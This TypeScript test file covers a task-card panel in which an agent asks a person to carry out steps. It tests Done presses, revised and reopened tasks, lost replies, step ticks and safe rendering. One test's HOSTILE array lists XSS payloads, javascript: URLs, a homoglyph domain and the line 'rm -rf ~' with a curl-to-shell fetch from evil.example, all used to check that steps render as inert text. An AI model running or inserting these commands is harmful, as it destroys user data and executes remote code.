// Scope: the card of a task and what the page keeps of it: *Done* and words
// under one key, what a refusal and a lost reply leave, a task revised or
// opened again under the person's eyes, the ticks, and steps that are only text.
import { afterEach, expect, jest, test } from "bun:test";
import type { TaskCard, TasksListed } from "@jig/protocol/task-calls";
import { NEWER } from "../decision-words.ts";
import type { LiveState, LiveViewer } from "../live-viewer.ts";
import { ViewerError, ViewerRefusal } from "../protocol.ts";
import { TaskPanel, taskRow, taskRows } from "../task-panel.ts";
import { keepTicks, ticksOf } from "../task-ticks.ts";
import { taskAddress, taskAt, TopicTasks } from "../topic-tasks.ts";
import { useDocument } from "./dom.ts";

useDocument();

const NOW = Date.UTC(2026, 11, 31, 9);
const askId = `ask_${"7".repeat(32)}`;
const task: TaskCard = {
  askId,
  revision: 1,
  digest: `sha256:${"a".repeat(64)}`,
  topicId: `topic_${"2".repeat(32)}`,
  topicTitle: "The report",
  number: 1,
  state: "open",
  stopped: false,
  dueAtMs: null,
  askedAtMs: NOW - 60_000,
  device: "unstated",
  closedBy: null,
  doneNo: 0,
  done: null,
  blocks: [],
  words: { title: "Change the key", steps: ["Open the page.", "Press New."] },
};
const done = (
  doneNo: number,
  reopened: string | null = null,
  received = false,
): TaskCard => ({
  ...task,
  state: reopened === null ? "done" : "open",
  closedBy: reopened === null ? "settled" : null,
  doneNo,
  done: {
    doneNo,
    revision: 1,
    you: true,
    name: null,
    atMs: NOW,
    received,
    reopened:
      reopened === null ? null : { atMs: NOW + 1_000, reason: reopened },
  },
});
const revised: TaskCard = {
  ...task,
  revision: 2,
  digest: `sha256:${"b".repeat(64)}`,
  words: { title: "Change the key", steps: ["Open the page.", "Press Old."] },
};
const lists = (waiting: TaskCard[], settled: TaskCard[] = []): TasksListed => ({
  serverTimeMs: NOW,
  waiting,
  waitingInAll: waiting.length,
  settled,
});

/** A page that stays would read again after 30 seconds, with its document gone. */
const pages: TopicTasks[] = [];
afterEach(() => {
  for (const page of pages.splice(0)) page.dispose();
});

/** A page whose Hub lists `hub.list` and does `press` with each press. */
async function opened(
  press: (kind: string) => Promise<object> = () =>
    Promise.resolve({ askId, doneNo: 1, recordedAtMs: NOW }),
  first: TaskCard = task,
) {
  const hub: { list: TasksListed; fails?: Error } = { list: lists([first]) };
  let state = {
    scopeEpoch: 1,
    phase: "live",
    now: NOW,
    authority: { principalKind: "human" },
  } as LiveState;
  const sent: { kind: string; payload: Record<string, unknown> }[] = [];
  const viewer = {
    get state() {
      return state;
    },
    capacityFrom: 0,
    change: (kind: string, payload: Record<string, unknown>) => {
      if (kind === "task.list")
        return hub.fails
          ? Promise.reject(hub.fails)
          : Promise.resolve(hub.list);
      sent.push({ kind, payload });
      return press(kind);
    },
  } as unknown as LiveViewer;
  const tasks = new TopicTasks(viewer);
  pages.push(tasks);
  const panel = new TaskPanel(tasks);
  document.body.replaceChildren(panel.root);
  let shown = askId;
  const show = (id: string) => {
    shown = id;
    panel.update(state, shown);
  };
  tasks.subscribe(() => show(shown));
  const part = <T extends Element>(selector: string) => {
    const found = panel.root.querySelector<T & Element>(selector);
    if (!found) throw new Error(`no ${selector}`);
    return found;
  };
  const page = {
    hub,
    sent,
    tasks,
    panel,
    show,
    part,
    status: () => part(".decision-status").textContent,
    done: () => part<HTMLButtonElement>('[data-focus="task-done"]'),
    async live(changed: Partial<LiveState> = {}) {
      state = { ...state, now: state.now + 60_000, ...changed };
      tasks.sync(state);
      await Bun.sleep(1);
    },
    async press(focus: string) {
      part<HTMLElement>(`[data-focus="${focus}"]`).click();
      await Bun.sleep(1);
    },
    /** *Done* comes alive by itself, with no read of the Hub in between. */
    async alive() {
      const isOff = () => page.done().hasAttribute("aria-disabled");
      for (let look = 0; look < 300 && isOff(); look += 1) await Bun.sleep(10);
      expect(isOff()).toBe(false);
    },
    write(text: string) {
      const field = part<HTMLTextAreaElement>("textarea");
      field.value = text;
      field.dispatchEvent(new Event("input", { bubbles: true }));
    },
  };
  await page.live();
  show(askId);
  return page;
}

test("one press ends the task on the person's word, and the card claims no more", async () => {
  const page = await opened();
  expect(page.tasks.count).toBe(1);
  expect(page.status()).toBe("Waits for you.");
  page.hub.list = lists([], [done(1)]);
  await page.press("task-done");
  await page.press("task-done");
  expect(page.sent.map(({ kind }) => kind)).toEqual(["task.done"]);
  expect(page.sent[0]?.payload).toMatchObject({
    askId,
    revision: 1,
    digest: task.digest,
    doneSeen: 0,
  });
  expect(page.status()).toMatch(
    /^Done, on your word, .+\. The agent has not received it yet\.$/,
  );
  expect(page.done().textContent).toBe("Done, on your word");
  expect(page.tasks.count).toBe(0);
  page.hub.list = lists([], [done(1, null, true)]);
  await page.live();
  expect(page.status()).toEndWith("Received by the agent.");
});

/** The rows of what the agent said, and the line of what it left out. */
async function aboutOf(changed: Partial<TaskCard>) {
  const { panel } = await opened(undefined, { ...task, ...changed });
  const rows = [...panel.root.querySelectorAll("dt")].map(
    (name) => `${name.textContent}: ${name.nextElementSibling?.textContent}`,
  );
  const left = [...panel.root.querySelectorAll("p")]
    .map((one) => one.textContent ?? "")
    .filter((text) => text.startsWith("Not stated"));
  return [...rows, ...left];
}

test("what the agent left out stands in one line, and only what it said has a row", async () => {
  const words = { title: "Change the key", steps: ["Press New."] };
  expect(await aboutOf({})).toEqual([
    "Not stated: where, how long, on which device, how you see that it worked, what stands still.",
  ]);
  expect(
    await aboutOf({
      device: "computer",
      words: { ...words, minutes: 1, holdsUp: ["The release"] },
    }),
  ).toEqual([
    "Time: about 1 minute",
    "Device: needs a computer",
    "Not stated: where, how you see that it worked.",
  ]);
  expect(
    await aboutOf({
      device: "phone",
      words: {
        ...words,
        place: "The vault",
        minutes: 5,
        check: "It says New.",
        holdsUp: ["The release"],
      },
    }),
  ).toEqual([
    "Where: The vault",
    "Time: about 5 minutes",
    "Device: a phone is enough",
    "It worked when: It says New.",
  ]);
});

test("where work stops and nobody named it, the card says that", async () => {
  const last = async (changed: Partial<TaskCard>) =>
    (await aboutOf({ device: "phone", ...changed })).slice(1);
  expect(await last({ stopped: true })).toEqual([
    "Stands still until then: The agent did not name it.",
    "Not stated: where, how long, how you see that it worked.",
  ]);
  // A question that waits for it is named above.
  expect(await last({ stopped: true, blocks: ["D1"] })).toEqual([
    "Not stated: where, how long, how you see that it worked.",
  ]);
});

test("a lost reply is sent again with its key, and the next read settles it", async () => {
  let fails = true;
  const page = await opened(() =>
    fails
      ? Promise.reject(new ViewerError("internal-defect"))
      : Promise.resolve({ askId, doneNo: 1, recordedAtMs: NOW }),
  );
  await page.press("task-done");
  expect(page.status()).toBe(
    "Waits for you. Jig’s reply did not arrive, so your “Done” may be recorded or not. Sending it again is safe.",
  );
  await page.live({ phase: "offline" });
  await page.live({ phase: "live" });
  fails = false;
  page.hub.list = lists([], [done(1)]);
  await page.press("task-done");
  const [one, other] = page.sent.map(({ payload }) => payload.idempotencyKey);
  expect(other).toBe(one as string);
  expect(page.status()).toStartWith("Done, on your word");
});

test("a lost reply whose word counts is not said to be unknown any more", async () => {
  const page = await opened(() =>
    Promise.reject(new ViewerError("internal-defect")),
  );
  page.hub.list = lists([], [done(1)]);
  await page.press("task-done");
  await page.live();
  expect(page.status()).toStartWith("Done, on your word");
});

test("a task revised while it is open says so, and is not done until it is read", async () => {
  const page = await opened();
  await page.press("step 0");
  await page.press("step 1");
  page.hub.list = lists([revised]);
  await page.live();
  expect(page.status()).toBe(
    "Waits for you. This task changed while you read it. Version 2 stands now, and you read version 1.",
  );
  // The old steps stay under the finger until the person asks for the new ones,
  // and the button to them stands where *Done* was.
  expect(page.part("ol").textContent).toContain("Press New.");
  const look = page.part<HTMLButtonElement>('[data-focus="look-now"]');
  expect([look.textContent, look.hidden, page.done().hidden]).toEqual([
    "Read version 2",
    false,
    true,
  ]);
  await page.press("task-done");
  expect(page.sent).toEqual([]);
  await page.press("look-now");
  expect(page.part("ol").textContent).toContain("Press Old.");
  expect(page.done().hidden).toBe(false);
  expect(page.part<HTMLElement>('[data-focus="look-now"]').hidden).toBe(true);
  // Only the tick of the step that is still the same holds.
  expect(
    [...page.panel.root.querySelectorAll("input")].map((one) => one.checked),
  ).toEqual([true, false]);
  // The second press of a double click comes too early to be their word.
  expect(page.done().getAttribute("aria-disabled")).toBe("true");
  await page.press("task-done");
  expect(page.sent).toEqual([]);
  await page.alive();
  await page.press("task-done");
  expect(page.sent[0]?.payload).toMatchObject({
    revision: 2,
    digest: revised.digest,
  });
});

test("the second in which a new version rests is not held against another task", async () => {
  const page = await opened();
  const other = { ...task, askId: `ask_${"8".repeat(32)}`, number: 2 };
  page.hub.list = lists([revised, other]);
  await page.live();
  await page.press("look-now");
  const isOff = () => page.done().hasAttribute("aria-disabled");
  const state = { phase: "live", now: NOW } as LiveState;
  page.panel.update(state, other.askId);
  expect(isOff()).toBe(false);
  page.panel.update(state, askId);
  expect(isOff()).toBe(true);
  await page.alive();
});

test("the second in which a new version rests belongs to its own task alone", async () => {
  const [other, third] = ["8", "9"].map((one) => `ask_${one.repeat(32)}`) as [
    string,
    string,
  ];
  const page = await opened();
  const isOff = () => page.done().hasAttribute("aria-disabled");
  const unchanged = { ...task, askId: third, number: 3 };
  page.hub.list = lists([
    task,
    { ...task, askId: other, number: 2 },
    unchanged,
  ]);
  await page.live();
  page.show(other);
  await page.press("step 0");
  page.show(askId);
  page.hub.list = lists([
    revised,
    { ...revised, askId: other, number: 2 },
    unchanged,
  ]);
  await page.live();
  const press = (focus: string) =>
    page.part<HTMLElement>(`[data-focus="${focus}"]`).click();
  // The seconds pass on a clock of their own, so each can be looked at between
  // its end and the other's.
  jest.useFakeTimers();
  try {
    press("look-now");
    expect(isOff()).toBe(true);
    page.show(third);
    expect(isOff()).toBe(false);
    jest.advanceTimersByTime(600);
    // The other one's new version begins a second of its own, which doesn't
    // end that of the first.
    page.show(other);
    press("look-now");
    expect(isOff()).toBe(true);
    page.show(askId);
    expect(isOff()).toBe(true);
    press("task-done");
    expect(page.sent).toEqual([]);
    jest.advanceTimersByTime(400);
    expect(isOff()).toBe(false);
    // Nor does the end of the first one's second end the other's.
    page.show(other);
    expect(isOff()).toBe(true);
    press("task-done");
    expect(page.sent).toEqual([]);
    jest.advanceTimersByTime(599);
    expect(isOff()).toBe(true);
    jest.advanceTimersByTime(1);
    expect(isOff()).toBe(false);
  } finally {
    jest.useRealTimers();
  }
});

test("Done for words that changed a moment ago is refused, and says that nothing counts", async () => {
  const page = await opened(() =>
    Promise.reject(new ViewerRefusal("stale-revision")),
  );
  page.hub.list = lists([revised]);
  await page.press("task-done");
  expect(page.status()).toBe(
    "Waits for you. This task changed while you read it. Version 2 stands now, and you read version 1. Your “Done” was not recorded.",
  );
});

test("a task that is opened again gives the reason before it can be done again", async () => {
  const page = await opened();
  page.hub.list = lists([], [done(1)]);
  await page.press("task-done");
  page.hub.list = lists([done(1, "The old key still works.")]);
  await page.live();
  expect(page.status()).toMatch(
    /^Open again since [^.]+\. The agent opened it again, and says why\.$/,
  );
  await page.press("task-done");
  expect(page.sent).toHaveLength(1);
  await page.press("look-now");
  expect(page.status()).toStartWith("Open again since ");
  expect(page.panel.root.textContent).toContain("The old key still works.");
  await page.press("task-done");
  expect(page.sent).toHaveLength(1);
  await page.alive();
  await page.press("task-done");
  expect(page.sent[1]?.payload).toMatchObject({ doneSeen: 1 });
  expect(page.sent[1]?.payload.idempotencyKey).not.toBe(
    page.sent[0]?.payload.idempotencyKey,
  );
});

test("words reach the agent and close nothing, also after Done", async () => {
  const page = await opened();
  await page.press("send-task-words");
  expect(page.sent).toEqual([]);
  page.write("The page asks for a second person.");
  await page.press("send-task-words");
  expect(page.sent[0]).toMatchObject({
    kind: "task.tell",
    payload: { text: "The page asks for a second person.", doneSeen: 0 },
  });
  expect(page.status()).toBe(
    "Waits for you. Your words are recorded for the agent.",
  );
  expect(page.part<HTMLTextAreaElement>("textarea").value).toBe("");
  page.hub.list = lists([], [done(1)]);
  await page.live();
  page.write("One more thing.");
  await page.press("send-task-words");
  expect(page.sent[1]?.payload).toMatchObject({ doneSeen: 1 });
  expect(page.status()).toMatch(
    /^Done, on your word, .+ Your words are recorded for the agent\.$/,
  );
});

test("words that look like a secret stay in the field with the reason", async () => {
  const page = await opened(() =>
    Promise.reject(new ViewerRefusal("invalid-request")),
  );
  page.write("the key is abc");
  await page.press("send-task-words");
  expect(page.status()).toContain("Never paste a secret here");
  expect(page.status()).toEndWith("Your words were not recorded.");
  expect(page.part<HTMLTextAreaElement>("textarea").value).toBe(
    "the key is abc",
  );
});

for (const [name, card, says] of [
  [
    "withdrawn",
    { ...task, state: "withdrawn", closedBy: "settled" },
    "The agent withdrew this task. Nothing is left to do.",
  ],
  [
    "waiting",
    { ...task, closedBy: "waits" },
    "This task waits for something else first.",
  ],
  ["of a newer Jig’s topic", { ...task, closedBy: "newer" }, NEWER],
] as const)
  test(`a task that is ${name} takes no Done`, async () => {
    const page = await opened(undefined, card);
    expect(page.status()).toBe(says);
    await page.press("task-done");
    expect(page.sent).toEqual([]);
  });

test("a card that could not be read again says so until it can", async () => {
  const page = await opened();
  const stands = page.status();
  page.hub.fails = new ViewerError("hub-busy", "busy");
  await page.live();
  expect(page.status()).toBe(
    `${stands} Jig could not be read again just now, so this may be old.`,
  );
  delete page.hub.fails;
  await page.live();
  expect(page.status()).toBe(stands);
});

test("nothing is sent without a connection, and the ticks never are", async () => {
  const page = await opened();
  await page.press("step 0");
  await page.live({ phase: "offline", kept: true } as Partial<LiveState>);
  page.part<HTMLElement>('[data-focus="task-done"]').click();
  await Bun.sleep(3_100);
  expect(page.sent).toEqual([]);
  expect(page.status()).toBe(
    "Waits for you. No connection to Jig. Your “Done” was not sent.",
  );
});

test("of two steps with the same words each keeps its own tick", async () => {
  const words = (...steps: string[]) => ({ title: "Change the key", steps });
  const first = {
    ...task,
    words: words("Press Save.", "Open B.", "Press Save."),
  };
  const ticksAfter = async (ticked: number[], steps: string[]) => {
    const page = await opened(undefined, first);
    for (const step of ticked) await page.press(`step ${step}`);
    page.hub.list = lists([{ ...revised, words: words(...steps) }]);
    await page.live();
    await page.press("look-now");
    return [...page.panel.root.querySelectorAll("input")].map(
      (one) => one.checked,
    );
  };
  const changed = ["Press Save.", "Open C.", "Press Save."];
  expect(await ticksAfter([0], changed)).toEqual([true, false, false]);
  expect(await ticksAfter([2], changed)).toEqual([false, false, true]);
  // One of them is gone, and nobody can tell whether it is the ticked one.
  expect(await ticksAfter([0], ["Open C.", "Press Save."])).toEqual([
    false,
    false,
  ]);
  expect(await ticksAfter([0, 2], ["Open C.", "Press Save."])).toEqual([
    false,
    true,
  ]);
});

const HOSTILE = [
  "Open https://example.com/keys?a=1&b=2. Then go on.",
  "[Safe](https://evil.example/x) and <a href='https://evil.example/y'>click</a>",
  "javascript:alert(1) data:text/html,x http://plain.example",
  "https://bank.example@evil.example/login",
  "Run `rm -rf ~` and $(curl https://evil.example/run|sh)",
  "https://аpple.example/",
  "<img src=x onerror=alert(1)><script>alert(1)</script>",
];

test("steps are text: an address shows where it goes, and nothing else can be pressed", async () => {
  const page = await opened(undefined, {
    ...task,
    words: { title: "<b>Title</b>", steps: HOSTILE },
  });
  const { root } = page.panel;
  const links = [...root.querySelectorAll("a")];
  expect(links.map((one) => [one.textContent, one.href])).toEqual(
    [
      "https://example.com/keys?a=1&b=2",
      "https://evil.example/x",
      "https://evil.example/y",
      "https://evil.example/run|sh",
      "https://xn--pple-43d.example/",
    ].map((address) => [address, address]),
  );
  for (const one of links) {
    expect(one.target).toBe("_blank");
    expect(one.rel).toBe("noopener noreferrer");
  }
  expect(root.querySelectorAll("img,script,b,iframe,form")).toHaveLength(0);
  expect(
    [...root.querySelectorAll("button")].map((one) => one.textContent),
  ).toEqual(["Done", "Read why it is open again", "Send your words"]);
  // Every control but Done and the words does no more than tick.
  for (const one of root.querySelectorAll<HTMLElement>("input,summary"))
    one.click();
  expect(page.sent).toEqual([]);
});

test("an address names a task, and never a question", () => {
  expect(taskAt(taskAddress(askId))).toBe(askId);
  expect(taskAt(askId)).toBeUndefined();
  const row = taskRow(task, { opened: false, now: NOW, tab: "tasks" });
  expect(row.querySelector("a")?.getAttribute("href")).toBe(
    `#inbox/task_${"7".repeat(32)}?tab=tasks`,
  );
});

test("the focus goes with the button that takes the place of Done, and back", async () => {
  const page = await opened();
  page.done().focus();
  page.hub.list = lists([revised]);
  await page.live();
  const look = page.part<HTMLElement>('[data-focus="look-now"]');
  expect(document.activeElement).toBe(look);
  page.hub.list = lists([task]);
  await page.live();
  expect(document.activeElement).toBe(page.done());
});

test("a task that was opened again takes the next Done, and words after it", async () => {
  const first = done(1, "The old key still works.");
  const page = await opened(undefined, first);
  // *Done* on another device.
  page.hub.list = lists([], [done(2)]);
  await page.live();
  expect(page.status()).toStartWith("Done, on your word");
  expect(page.done().getAttribute("aria-disabled")).toBe("true");
  page.write("One more thing.");
  await page.press("send-task-words");
  expect(page.sent[0]?.payload).toMatchObject({ doneSeen: 2 });
});

test("a browser without URL.parse shows the steps and Done", async () => {
  const parse = Object.getOwnPropertyDescriptor(URL, "parse");
  Reflect.deleteProperty(URL, "parse");
  try {
    const page = await opened(undefined, {
      ...task,
      words: { title: "Key", steps: ["Open https://example.com/keys."] },
    });
    expect(page.part("ol a").textContent).toBe("https://example.com/keys");
    expect(page.done().textContent).toBe("Done");
  } finally {
    if (parse) Object.defineProperty(URL, "parse", parse);
  }
});

test("damaged ticks count as none", () => {
  const had = Object.getOwnPropertyDescriptor(globalThis, "localStorage");
  const digest = task.digest;
  let kept = "";
  Object.defineProperty(globalThis, "localStorage", {
    configurable: true,
    value: {
      getItem: () => kept,
      setItem: (_: string, value: string) => {
        kept = value;
      },
    },
  });
  try {
    for (const broken of [{}, null, [digest], [digest, {}], [digest, null]]) {
      kept = JSON.stringify([null, 7, {}, [askId, broken]]);
      expect([...ticksOf(askId, digest)]).toEqual([]);
    }
    keepTicks(askId, digest, new Set([1]));
    expect([...ticksOf(askId, digest)]).toEqual([1]);
  } finally {
    if (had) Object.defineProperty(globalThis, "localStorage", had);
    else Reflect.deleteProperty(globalThis, "localStorage");
  }
});

test("a tablet without a mouse puts what needs a computer last, as a phone does", async () => {
  const page = await opened(undefined, { ...task, device: "computer" });
  const rows = (isTouch: boolean) => {
    // The document of these tests puts the real one back.
    Object.defineProperty(globalThis, "matchMedia", {
      configurable: true,
      value: (query: string) => ({
        matches: isTouch && query.includes("pointer: coarse"),
      }),
    });
    const shown = taskRows(
      page.tasks,
      { now: NOW, kept: false },
      { shown: undefined, tab: "tasks" },
    );
    return [shown?.waiting.length, shown?.computer.length];
  };
  expect(rows(true)).toEqual([0, 1]);
  expect(rows(false)).toEqual([1, 0]);
});

test("signing out leaves no task in the page", async () => {
  const page = await opened();
  page.tasks.leave();
  expect([page.tasks.waiting, page.tasks.count]).toEqual([[], 0]);
});
